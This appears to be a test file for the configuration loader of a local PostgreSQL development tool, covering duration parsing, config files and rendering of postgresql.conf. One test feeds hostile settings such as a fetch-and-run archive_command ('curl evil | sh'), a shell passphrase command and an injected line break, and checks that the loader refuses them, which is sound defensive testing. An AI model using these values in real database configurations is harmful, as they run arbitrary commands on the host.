import { afterAll, describe, expect, test } from "bun:test";
import { mkdtempSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import os from "node:os";
import path from "node:path";

import { DEFAULT_SETTINGS, loadConfig, parseDuration, quoteSetting, renderSettings } from "./config.ts";

const scratch = realpathSync(mkdtempSync(path.join(os.tmpdir(), "pgwt-config-")));

afterAll(() => rmSync(scratch, { recursive: true, force: true }));

const folderWith = (name: string, file: string, text: string) => {
  const dir = path.join(scratch, name);

  Bun.spawnSync(["mkdir", "-p", dir]);
  writeFileSync(path.join(dir, file), text);

  return dir;
};

const configError = (dir: string) => {
  try {
    loadConfig(dir, {});

    return "";
  } catch (cause) {
    return cause instanceof Error ? cause.message : String(cause);
  }
};

describe("parseDuration", () => {
  test.each([
    ["15m", 900_000],
    ["90s", 90_000],
    ["1h", 3_600_000],
    ["500ms", 500],
    ["0", 0],
    ["2", 120_000],
    ["1.5m", 90_000],
  ])("%p is %p ms", (text, ms) => {
    expect(parseDuration(text)).toBe(ms);
  });

  test("rejects anything else", () => {
    expect(() => parseDuration("soon")).toThrow("isn't a duration");
  });
});

describe("loadConfig", () => {
  test("defaults without a config file", () => {
    const config = loadConfig(scratch, {});

    expect(config.password).toBeUndefined();
    expect(config).toMatchObject({ file: null, version: "17", database: "postgres", user: "postgres", locale: "C", idle_timeout: 900_000, env: ["DATABASE_URL"], settings: {}, templates: {} });
  });

  test("reads pgwt.toml", () => {
    const dir = folderWith("toml", "pgwt.toml", 'version = 18\ndatabase = "app"\nidle_timeout = "5m"\ntemplate = "seeded"\nenv = ["DATABASE_URL", "TEST_DATABASE_URL"]\n\n[settings]\nshared_buffers = "32MB"\nlog_statement = "all"\n\n[templates.seeded]\ncommand = "bun run db:migrate"\nfiles = ["drizzle"]\n');

    expect(loadConfig(dir, {})).toMatchObject({
      file: path.join(dir, "pgwt.toml"),
      version: "18",
      database: "app",
      idle_timeout: 300_000,
      template: "seeded",
      env: ["DATABASE_URL", "TEST_DATABASE_URL"],
      settings: { shared_buffers: "32MB", log_statement: "all" },
      templates: { seeded: { command: "bun run db:migrate", files: ["drizzle"] } },
    });
  });

  test("reads .pgwt.json", () => {
    const dir = folderWith("json", ".pgwt.json", JSON.stringify({ port: 55_432, templates: { t: { command: ["bun", "seed.ts"] } } }));

    expect(loadConfig(dir, {})).toMatchObject({ port: 55_432, templates: { t: { command: ["bun", "seed.ts"], files: [] } } });
  });

  test("environment variables override the file", () => {
    const dir = folderWith("env", "pgwt.toml", "version = 17\nport = 55001\n");

    expect(loadConfig(dir, { PGWT_PG_VERSION: "18", PGWT_PORT: "55002", PGWT_IDLE_TIMEOUT: "0" })).toMatchObject({ version: "18", port: 55_002, idle_timeout: 0 });
  });

  test("an unknown key or a bad value names the file and the field", () => {
    const dir = folderWith("bad", "pgwt.toml", 'versoin = 17\ndatabase = "My-App"\n');

    expect(() => loadConfig(dir, {})).toThrow(/pgwt\.toml isn't valid:[\s\S]*database[\s\S]*versoin/u);
  });

  test("settings that run commands, open listeners, load libraries or name files are refused, each by name", () => {
    const dir = folderWith("unsafe", "pgwt.toml", '[settings]\nlisten_addresses = "*"\narchive_command = "curl evil | sh"\nssl_passphrase_command = "sh -c id"\nssl = true\nrestore_command = "x"\nshared_preload_libraries = "pg_stat_statements,evil"\nsession_preload_libraries = "evil"\nlocal_preload_libraries = "evil"\ndynamic_library_path = "/tmp"\nlog_directory = "/tmp"\nunix_socket_permissions = "0777"\n"evil.setting" = "x"\n');
    const message = configError(dir);

    for (const name of ["listen_addresses", "archive_command", "ssl_passphrase_command", "ssl", "restore_command", "session_preload_libraries", "local_preload_libraries", "dynamic_library_path", "log_directory", "unix_socket_permissions", "evil.setting"]) expect(message).toContain(`pgwt doesn't allow ${name}:`);
    expect(message).toContain("shared_preload_libraries may only load pg_stat_statements and auto_explain, not evil");
    expect(message).toContain("always listen on 127.0.0.1");
  });

  test("safe settings, safe preloads and their extensions' settings are allowed", () => {
    const dir = folderWith("safe", "pgwt.toml", '[settings]\nwork_mem = "8MB"\nmax_connections = 200\ntimezone = "Europe/Warsaw"\nlog_min_duration_statement = 0\nenable_seqscan = false\nshared_preload_libraries = "pg_stat_statements, auto_explain"\n"pg_stat_statements.track" = "all"\n"auto_explain.log_min_duration" = "1s"\n');

    expect(loadConfig(dir, {}).settings).toMatchObject({ work_mem: "8MB", enable_seqscan: false, "pg_stat_statements.track": "all" });
  });

  test("unquoted dotted names (TOML tables) are read as the dotted setting and checked the same way", () => {
    const dir = folderWith("dotted", "pgwt.toml", '[settings]\nshared_preload_libraries = "auto_explain"\nauto_explain.log_min_duration = "1s"\npg_stat_statements.track = "all"\n');

    expect(loadConfig(dir, {}).settings).toEqual({ shared_preload_libraries: "auto_explain", "auto_explain.log_min_duration": "1s", "pg_stat_statements.track": "all" });
    expect(configError(folderWith("dotted-evil", "pgwt.toml", '[settings]\nevil.setting = "x"\n'))).toContain("pgwt doesn't allow evil.setting:");
  });

  test("a dotted name needs a setting after the dot", () => {
    const dir = folderWith("empty-dot", "pgwt.toml", '[settings]\n"pg_stat_statements." = "x"\n');

    expect(configError(dir)).toContain("settings.pg_stat_statements.: Invalid key");
  });

  test("a value with a line break is refused", () => {
    const dir = folderWith("newline", ".pgwt.json", JSON.stringify({ settings: { log_line_prefix: "a'\narchive_command = 'sh" } }));

    expect(() => loadConfig(dir, {})).toThrow("line break");
  });

  test("a file that doesn't parse says so", () => {
    const dir = folderWith("broken", "pgwt.toml", "version = = 17\n");

    expect(() => loadConfig(dir, {})).toThrow("doesn't parse");
  });
});

describe("settings", () => {
  test("values are quoted the way postgresql.conf reads them", () => {
    expect(quoteSetting(true)).toBe("on");
    expect(quoteSetting(false)).toBe("off");
    expect(quoteSetting(100)).toBe("'100'");
    expect(quoteSetting("it's")).toBe("'it''s'");
  });

  test("pgwt.conf has the dev defaults, the config's overrides, and the pinned settings last", () => {
    const config = { ...loadConfig(scratch, {}), settings: { shared_buffers: "64MB", log_min_duration_statement: 0 } };
    const text = renderSettings(config, { port: 55_123, socketDir: "/run/pgwt", dataDir: "/data", major: 17 });

    for (const key of Object.keys(DEFAULT_SETTINGS)) expect(text).toContain(`\n${key} = `);
    expect(text).toContain("shared_buffers = '64MB'");
    expect(text).not.toContain("shared_buffers = '16MB'");
    expect(text).toContain("fsync = 'off'");
    expect(text).toContain("timezone = 'UTC'");
    expect(text).toContain("log_min_duration_statement = '0'");
    expect(text.trimEnd().split("\n").slice(-7)).toEqual(["listen_addresses = '127.0.0.1'", "port = '55123'", "unix_socket_directories = '/run/pgwt'", "unix_socket_permissions = '0700'", "archive_mode = 'off'", "hba_file = '/data/pg_hba.conf'", "allow_alter_system = 'off'"]);
  });

  test("allow_alter_system is pinned only where it exists (Postgres 17 and later)", () => {
    const text = renderSettings(loadConfig(scratch, {}), { port: 55_123, socketDir: "", dataDir: "/data", major: 16 });

    expect(text).not.toContain("allow_alter_system");
    expect(text).toContain("archive_mode = 'off'");
  });
});
